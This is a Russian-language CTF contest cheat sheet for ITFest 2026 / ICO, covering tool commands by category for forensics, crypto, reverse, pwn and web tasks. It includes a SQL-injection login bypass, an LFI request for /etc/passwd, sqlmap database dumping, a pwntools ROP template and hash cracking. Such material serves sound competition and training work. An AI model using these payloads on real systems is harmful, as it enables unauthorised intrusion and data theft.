# ГЛАВНАЯ ШПАРГАЛКА — ITFest 2026 / ICO (всё в одном месте)

> **ITFest:** флаг `f13{...}`, задания на английском, 6 категорий: Web · Reverse · PWN · Crypto · Forensics · Misc.
> Правила и тактика — `ITFEST_START.md`. Агентный ИИ (Claude Code, Codex и т.п.) запрещён, браузерный чат — только как справочник.
> `~/ico2027` ниже = папка репо (`setup.sh` сам делает такую ссылку).

## ПЕРЕД СТАРТОМ
> Растерялся — `bash ~/ico2027/scripts/go.sh` (меню: файл/сайт/строка/nc/RSA).

```bash
cd ~/ico2027 && source .venv/bin/activate && bash scripts/doctor.sh
export FLAG_RE='f13\{'                  # формат флага для всех скриптов
```
Закрыть агентные ИИ-инструменты. На ICO дополнительно: `sudo systemctl stop ollama`, OBS → Start Recording до открытия платформы.

---

## ШАГ 0 — на любой новый файл задания
```bash
python3 ~/ico2027/scripts/flag_hunt.py F     # флаг прямо в файле / в base64 / hex / rot13 / внутри zip
grep -rao 'f13{[^}]*}' .                     # то же самое руками по всей папке
file F
sha256sum F
xxd -l 128 F                  # заголовок в hex
tail -c 128 F | xxd           # хвост файла
strings -a -n 6 F | grep -Ei 'flag|ico\{|key|pass|token|http'
exiftool F
binwalk F
```
Или разом (если положил скрипт в repo):
```bash
~/ico2027/scripts/auto_triage.sh F
```
Он сам скажет, к какой категории похож файл, и подскажет команды ниже.

---

## FORENSICS
Когда: подозрительный файл, архив, дамп, надо найти скрытое.
```bash
foremost -i F -o carved/              # вытащить встроенные файлы по сигнатурам
binwalk -e F                          # то же самое, другой инструмент, часто находит больше
python3 ~/ico2027/scripts/entropy.py F        # высокая энтропия (~8) = зашифровано/сжато, низкая = обычный текст/код
python3 ~/ico2027/scripts/file_triage.py F    # авто: hash+entropy+strings разом, для быстрого первого взгляда
unzip -l F                            # список файлов в архиве, без распаковки
zip2john F > hash.txt && john hash.txt  # если архив запаролен — вытащить хеш пароля и взломать локальным словарём
python3 ~/ico2027/scripts/png_chunks.py F     # проверка CRC PNG-чанков — если CRC не совпадает, чанк подделан/содержит данные
```

### Дампы памяти (Windows/Linux RAM dump, .raw/.mem/.vmem)
Когда: дали файл дампа оперативной памяти, нужно вытащить процессы/пароли/сетевые соединения.
```bash
python3 ~/ico2027/scripts/vol.py -f F windows.info      # определить профиль/версию ОС
python3 ~/ico2027/scripts/vol.py -f F windows.pslist    # список процессов
python3 ~/ico2027/scripts/vol.py -f F windows.cmdline   # аргументы командной строки процессов
python3 ~/ico2027/scripts/vol.py -f F windows.filescan | grep -i flag   # поиск файлов с "flag" в имени
python3 ~/ico2027/scripts/vol.py -f F windows.netscan   # сетевые соединения на момент дампа
```
(для Linux-дампов — те же плагины с префиксом `linux.` вместо `windows.`)

### Взлом хешей паролей
Когда: есть хеш (MD5/SHA1/NTLM/bcrypt и т.д.), нужно подобрать пароль.
```bash
hashid 'ХЕШ'                                             # определить тип хеша
hashcat -m 0 hash.txt ~/ico2027/wordlists/rockyou.txt     # -m 0 = MD5, подбор по словарю
john --wordlist=~/ico2027/wordlists/rockyou.txt hash.txt  # альтернатива hashcat
```
Номер режима (`-m`) для hashcat меняется под тип хеша — `hashid` подскажет какой.

## STEGO
Когда: картинка/аудио, а в forensics ничего явного не нашлось.
```bash
zsteg F                                       # PNG/BMP — LSB стеганография
python3 ~/ico2027/scripts/lsb_image.py F      # свой LSB-анализатор
sox F -n spectrogram -o spec.png              # звук -> спектрограмма (флаг может быть виден глазами)
ffprobe -hide_banner F                        # метаданные медиа
```

## CRYPTO
Когда: строка/число, текстовый файл с шифротекстом, задача про RSA/LCG/hash.
```bash
python3 ~/ico2027/scripts/base_decode.py F           # base16/32/64/85 разом
python3 ~/ico2027/scripts/xor_singlebyte.py F         # подбор XOR-ключа (авто-ранжирование)
python3 ~/ico2027/scripts/hash_report.py F            # md5/sha1/sha256/sha512
python3 ~/ico2027/scripts/rsa_helpers.py N E C        # факторизация малого RSA-модуля + расшифровка
python3 ~/ico2027/scripts/lcg_solver.py X0 X1 X2      # восстановить a,c генератора по 3 состояниям
python3 ~/ico2027/scripts/lcg_predict.py X A C -n 20  # предсказать следующие 20 значений
python3 -c 'print(pow(A,-1,M))'                       # обратный элемент по модулю
python3 -c 'import sympy; print(sympy.factorint(N))'  # факторизация числа
python3 -c 'from z3 import *; x=Int("x"); s=Solver(); s.add(x>10,x<20); print(s.check(), s.model())'  # система ограничений
```

## NETWORK (pcap-файлы)
Когда: дали .pcap/.pcapng.
```bash
capinfos F                                            # общая сводка
tshark -r F -q -z io,phs                              # какие протоколы вообще есть
tshark -r F -Y dns -T fields -e dns.qry.name | sort -u  # все DNS-запросы
tshark -r F -Y 'http.request'                          # HTTP-запросы
tshark -r F -z follow,tcp,ascii,0                       # содержимое конкретного TCP-потока
tshark -r F -Y tls.handshake                            # TLS handshake
python3 ~/ico2027/scripts/dns_join_decode.py F          # если флаг спрятан по кускам в DNS-метках
python3 ~/ico2027/scripts/pcap_summary.py F             # свод по IP-парам
wireshark F                                             # GUI — если командной строки мало и надо покликать руками
```
Если удобнее визуально: в Wireshark открой файл, `Statistics → Conversations` — те же данные, что `pcap_summary.py`, но глазами.

## REVERSE (бинарник без сети)
Когда: дали ELF/PE, надо понять логику/вытащить константу.
```bash
file BIN
checksec --file=BIN                                   # какие защиты стоят (NX, PIE, canary...)
readelf -h BIN; readelf -S BIN; readelf -s BIN        # заголовок/секции/символы
objdump -d -M intel BIN | less                        # дизасм в Intel-синтаксисе
strings -a BIN | grep -Ei 'flag|secret|admin|win|password|token'
ldd BIN                                               # какие либы подключены
nm -an BIN | grep -Ei 'win|flag|admin'                # подозрительные символы
gdb -q BIN -ex 'set disassembly-flavor intel' -ex 'disassemble main' -ex quit
python3 ~/ico2027/scripts/elf_triage.py BIN           # ELF-сводка в удобном виде
python3 ~/ico2027/scripts/pe_triage.py BIN            # то же для Windows PE
```
Дальше — Ghidra/IDA GUI, если логика сложная и командной строки мало.

## PWN (эксплуатация бинарника, x86_64, обычно есть nc host:port)
Когда: дали бинарник + адрес удалённого сервиса.
```bash
checksec --file=BIN
python3 ~/ico2027/scripts/offset_finder.py --length 500          # сгенерировать cyclic pattern
python3 ~/ico2027/scripts/offset_finder.py --value 0xADDRЕСС     # найти offset по значению из краша
ROPgadget --binary BIN                                # все ROP-гаджеты
ROPgadget --binary BIN | grep -E 'pop rdi|ret'         # конкретно pop rdi; ret
```
Шаблон эксплойта (`pwntools`):
```python
from pwn import *
context.binary = ELF('./chall', checksec=False)
io = process(context.binary.path)      # локально
# io = remote('HOST', PORT)            # на контесте — так
payload = flat({OFFSET: [RET, POP_RDI, ARG, WIN]})
io.sendline(payload)
io.interactive()
```
Format string:
```python
# payload = fmtstr_payload(OFFSET, {TARGET_ADDR: VALUE}, write_size='byte')
```

## ГОТОВЫЕ PAYLOAD
Копируй строки из `08_PAYLOADS/` (SQL, NoSQL/JSON, XSS, LFI/RCE/SSRF/XXE/SSTI, JWT, crypto, pwn, forensics).
Разведка Web одной командой: `python3 ~/ico2027/scripts/web_recon.py http://TARGET/?id=1 --sqli --xss`.
Сайты по категориям и приёмщик данных (webhook.site) — `08_PAYLOADS/00_ONLINE_TOOLS.md`.

## WEB
Когда: дали URL веб-приложения.
```bash
curl -skI URL                                         # заголовки ответа
curl -sk URL -o page.html                             # сохранить главную
curl -sk URL/robots.txt
curl -sk URL/sitemap.xml
curl -sk -X OPTIONS URL                                # разрешённые HTTP-методы
ffuf -u URL/FUZZ -w ~/ico2027/wordlists/common.txt -mc 200,301,302,403   # перебор путей
python3 ~/ico2027/scripts/form_parser.py page.html     # разобрать формы из сохранённого HTML
python3 ~/ico2027/scripts/json_paths.py response.json  # пути ключей в JSON (для API)
jq . response.json                                     # красиво отформатировать JSON для чтения глазами
jq '.data.flag' response.json                          # вытащить конкретное поле, если знаешь путь
```
SQLi (только на разрешённый по правилам таргет!):
```bash
curl -sk -X POST URL --data-urlencode "username=' OR 1=1-- -" --data-urlencode 'password=x'
```
Автоматизированный поиск/эксплуатация SQLi (когда ручной payload выше сработал или похоже на SQLi):
```bash
sqlmap -u "URL?id=1" --batch --dbs                    # найти базы данных
sqlmap -u "URL?id=1" --batch -D имя_базы --tables      # таблицы в базе
sqlmap -u "URL?id=1" --batch -D имя_базы -T таблица --dump   # выгрузить данные
sqlmap -u "URL" --data="username=x&password=y" --batch --dbs  # если параметры в POST-теле
```
`--batch` — не задавать интерактивных вопросов, брать значения по умолчанию (важно для скорости на контесте).

Поиск скрытых директорий/файлов на сервере:
```bash
gobuster dir -u URL -w ~/ico2027/wordlists/common.txt -x php,txt,html   # перебор путей + расширений
nikto -h URL                                            # автоматический скан известных уязвимостей/файлов
```

SSTI-пробники в поле ввода: `{{7*7}}` / `${7*7}` / `#{7*7}` — если вернулось "49", есть шаблонная инъекция
LFI: `curl -sk "URL?file=../../../../etc/passwd"`
Работа с локальной базой (если задача даёт .db/.sqlite файл):
```bash
sqlite3 F ".tables"                # список таблиц
sqlite3 F ".dump" | less           # вся структура + данные
sqlite3 F "SELECT * FROM users;"   # прямой запрос
```

---

## MISC
Когда: «нестандартное» задание, логика, кодировки, игры, джейлы, QR, архивы-матрёшки.
```bash
python3 ~/ico2027/scripts/decode_all.py 'СТРОКА'      # base64/32/58/85, hex, binary, morse, rot, zlib — слоями
python3 ~/ico2027/scripts/decode_all.py -f file.txt
bash ~/ico2027/scripts/machine.sh F                     # архив в архиве в архиве — распакует рекурсивно
zbarimg -q --raw qr.png                                  # прочитать QR/штрихкод
nc HOST PORT                                             # подключиться к сервису задачи
```
Чек-лист Misc:
- **Название и описание — подсказка.** Слово в названии часто = нужный шифр/инструмент.
- Странные символы: CyberChef → **Magic** (волшебная палочка) или dcode.fr → *Cipher Identifier*.
- `++++[>+++<-]` — Brainfuck; `Ook.` — Ook; пробелы/табы — Whitespace; много `()` и `[]` — JSFuck. Онлайн-интерпретаторы: dcode.fr, tio.run.
- Python-джейл (`nc` даёт `>>>`): узнай, что запрещено, через `help()`, `dir()`, `globals()`; справочник — `05_REPOS/PayloadsAllTheThings` и HackTricks → «Bypass Python sandboxes».
- Игра/викторина по `nc`: автоматизируй ответы через `pwntools` (`remote`, `recvuntil`, `sendline`) — это не брутфорс флага, а решение задачи.
- Картинка с текстом/шумом: поиграй уровнями/цветами (StegSolve, `convert F -negate`, `zsteg -a F`).
- Git-репо в задании: `git log --all -p`, `git reflog`, `git stash list` — флаг в удалённом коммите.

## КОДИРОВКИ И ШИФРЫ — как узнать на глаз
| Видишь | Скорее всего | Чем |
|---|---|---|
| `A-Za-z0-9+/` и `=` в конце | Base64 | `base64 -d`, decode_all |
| только `A-Z2-7` и `=` | Base32 | decode_all |
| `0-9a-f`, чётная длина | Hex | `xxd -r -p` |
| `0`/`1` группами по 8 | Binary | decode_all |
| `.- -...` | Морзе | decode_all |
| `%2F%3D` | URL-encoding | decode_all |
| `s13{...}` / буквы сдвинуты | ROT13 / Цезарь | decode_all (все сдвиги) |
| буквы, но не сдвиг | Виженер/подстановка | dcode.fr, quipqiup.com |
| 32/40/64 hex-символа | MD5/SHA1/SHA256 | crackstation.net, `hashcat`, `john` |
| `$2y$`, `$6$`, `$1$` | bcrypt / sha512crypt / md5crypt | `john --wordlist=rockyou.txt` |
| `eyJ...` с двумя точками | JWT | jwt.io, `python3 -c "import jwt;print(jwt.decode(T,options={'verify_signature':False}))"` |

## CRYPTO — где обычно ошибка
Прочитай исходник шифрования и проверь по списку:
- **RSA:** маленький `e` (=3) и короткое сообщение · общий `n` или общий множитель у двух ключей (`gcd`) · `p` и `q` близко (Ферма) · очень большой `e` (Винер) · `n` есть на factordb.com. Всё это пробует `scripts/rsa_auto.py` и `05_REPOS/RsaCtfTool`.
- **XOR:** короткий повторяющийся ключ · известный кусок открытого текста (`f13{` — первые 4 байта ключа!).
- **AES:** режим ECB (одинаковые блоки → одинаковый шифртекст) · повтор nonce/IV в CTR/GCM · ключ из слабого генератора/времени.
- **Хеши:** `hash(secret||msg)` → удлинение (`scripts/length_extension_template.py`).
- **Генераторы:** `random` с известным seed/временем · LCG (`scripts/lcg_solver.py`).
- Математика: `sympy`, `gmpy2.iroot`, `z3` — в `.venv` уже есть.

## WEB — порядок разбора
1. Ctrl+U (исходник), DevTools → Network (запросы/ответы), Application (cookies, localStorage).
2. `/robots.txt`, `/sitemap.xml`, `/.git/`, `/.env`, `/backup`, `/admin`, `/api` — `ffuf`/`gobuster` со словарём `wordlists/common.txt`.
3. **Дали исходники — читай код в первую очередь.** Ищи: где пользовательский ввод попадает в SQL, шаблон, путь к файлу, команду ОС, URL-запрос, десериализацию; как проверяется сессия/JWT/роль.
4. Cookies/JWT: что внутри (base64/jwt.io)? Можно ли поменять роль?
5. Справочник техник: `05_REPOS/PayloadsAllTheThings/<тема>/README.md`, HackTricks, PortSwigger Academy.
6. Burp Suite Community (Proxy → Repeater) — удобнее curl, когда надо много раз менять запрос.

## REVERSE — не только ELF
| Что дали | Чем открыть |
|---|---|
| ELF/PE | Ghidra (`main`, ищи сравнение ввода), `ltrace ./bin` (видно strcmp с правильным ответом) |
| `.pyc` / PyInstaller exe | `pyinstxtractor`, `pycdc` / `uncompyle6` |
| `.jar` / `.apk` | jadx-gui |
| .NET exe | dnSpy / ILSpy |
| JS (обфускация) | DevTools → Sources → Pretty print; deobfuscate.io |
| упакован UPX | `upx -d bin` |
| проверка посимвольно | перепиши логику в Python и обратни, или `z3` |

## FORENSICS — дополнительно
```bash
# PCAP: в Wireshark — Statistics → Protocol Hierarchy; File → Export Objects → HTTP/SMB/FTP
tshark -r F --export-objects http,out_http/       # вытащить файлы из HTTP
tshark -r F -Y 'ftp || ftp-data || telnet' -z follow,tcp,ascii,0
# Образ диска (.img/.dd/.E01)
mmls disk.img; fls -r -o OFFSET disk.img; icat -o OFFSET disk.img INODE > out   # sleuthkit
# Документы
pdftotext F.pdf -; qpdf --qdf F.pdf out.pdf; olevba doc.docm                     # PDF / макросы Office
unzip -o file.docx -d docx/                                                     # docx/xlsx/pptx = zip
```

---

## Если завис на задаче больше 15 минут
1. Заново `file` + `strings` + метаданные — медленно, глазами.
2. Название задачи/файла часто прямая подсказка (например "lcg" → крипто-блок выше).
3. Сравни размер файла с видимым контентом — что-то может быть спрятано.
4. Проверь все эндпоинты/порты ещё раз.
5. Переключись на другую подзадачу/категорию, вернись позже — время дороже гордости.

---

## ПОСЛЕ КАЖДОГО ФЛАГА (ITFest)
1. Сразу сдать флаг (тай-брейк по времени последнего флага).
2. `cp writeups/TEMPLATE.md writeups/<задача>.md` — 3–5 строк: что дали, что заметил, команды, флаг. Организаторы могут попросить writeup.
3. Сохранить скрипт решения рядом с writeup.

## КОНЕЦ ДНЯ ICO — обязательный чек-лист (только для ICO)
```bash
# 1. Остановить запись в OBS
# 2. Посчитать хеши
sha256sum recording1.mkv recording2.mkv > DIGEST.txt
# 3. Загрузить DIGEST.txt на Google Drive — в течение 30 минут
# 4. Загрузить сами записи — до 22:00 (день1) / 14:30 (день2)
# 5. НЕ трогать DIGEST.txt после отправки — любое изменение после 16:30 аннулирует все записи дня
```
